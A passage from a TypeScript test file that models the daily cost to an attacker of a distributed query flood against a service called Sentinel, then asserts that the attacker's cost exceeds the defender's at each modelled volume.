    //   identityCost  = ≥1 Enterprise accounts; NOTE: a CONTRIBUTE flood past
    //                   the per-account quota needs K accounts (covered in the
    //                   global-storage test — storage is ~free vs K accounts)
    //   bandwidthCost = attacker egress for the connection volume
    //   computeCost   = driver instance(s) issuing requests
    // A no-proxy alternative (attacker's OWN VPSes) is modeled as ownedInfra.
    const reqPerIpPerDay = UNIT_PRICES.edgeRatePerIpPerMin * 1440; // 86,400
    const bandwidth = (V: number) => ((V * UNIT_PRICES.responseBytes) / 1e9) * UNIT_PRICES.egressPerGb;
    const attackerDaily = (V: number) => {
      const k = Math.max(1, Math.ceil(V / reqPerIpPerDay));
      return {
        k,
        proxyCost: k * UNIT_PRICES.proxyPerIpPerDay,
        ownedInfra: k * UNIT_PRICES.ownedVpsPerDay,
        enterprise: UNIT_PRICES.enterprisePerMonth / 30,
        bandwidthCost: bandwidth(V),
        computeCost: UNIT_PRICES.ownedVpsPerDay,
      };
    };
    const attackerTotal = (V: number, mode: 'proxy' | 'owned') => {
      const a = attackerDaily(V);
      return mode === 'proxy'
        ? a.proxyCost + a.enterprise + a.bandwidthCost + a.computeCost
        : a.ownedInfra + a.enterprise + a.bandwidthCost + a.computeCost;
    };
    const breakEven = (V: number, mode: 'proxy' | 'owned') => {
      const sentinel = V * routes.query.cost + bandwidth(V); // defender pays egress too
      const attacker = attackerTotal(V, mode);
      return { V, mode, sentinelDaily: sentinel, attackerDaily: attacker, ratio: sentinel / attacker };
    };

    for (const V of [1e3, 1e5, 1e6, 1e7]) {
      const a = attackerDaily(V);
      console.log(
        `[COST] distributed query attack @${V.toLocaleString()}/day (K=${a.k} IPs):\n` +
          `    attacker breakdown: proxy $${a.proxyCost.toFixed(2)} + ownedInfra $${a.ownedInfra.toFixed(2)} + ` +
          `enterprise $${a.enterprise.toFixed(2)} + bandwidth $${a.bandwidthCost.toFixed(2)} + compute $${a.computeCost.toFixed(2)}\n` +
          `    break-even (proxy):  Sentinel $${breakEven(V, 'proxy').sentinelDaily.toFixed(4)} vs attacker ` +
          `$${breakEven(V, 'proxy').attackerDaily.toFixed(2)} → ${breakEven(V, 'proxy').ratio.toFixed(4)}\n` +
          `    break-even (owned):  Sentinel $${breakEven(V, 'owned').sentinelDaily.toFixed(4)} vs attacker ` +
          `$${breakEven(V, 'owned').attackerDaily.toFixed(2)} → ${breakEven(V, 'owned').ratio.toFixed(4)}`,
      );
    }

    // Invariants asserted: the per-request cost is bounded and, at every
    // modeled volume tested, the attacker spends MORE than Sentinel to sustain
    // it (break-even < 1) under BOTH attack modes (proxies and owned infra).
    expect(routes.query.cost).toBeGreaterThan(0);
    expect(routes.query.cost).toBeLessThan(5e-6); // < $5/1M per request
    expect(breakEven(1e7, 'proxy').ratio).toBeLessThan(1);
    expect(breakEven(1e7, 'owned').ratio).toBeLessThan(1);
  });
});

async function measureAvg(n: number, fn: () => Promise<Response>): Promise<number> {
  for (let i = 0; i < 2; i++) await fn(); // warm
  const times: number[] = [];
  for (let i = 0; i < n; i++) {
    const t0 = performance.now();
    await fn();
    times.push(performance.now() - t0);
  }
  times.sort((a, b) => a - b);
  return times[Math.floor(times.length / 2)];
}
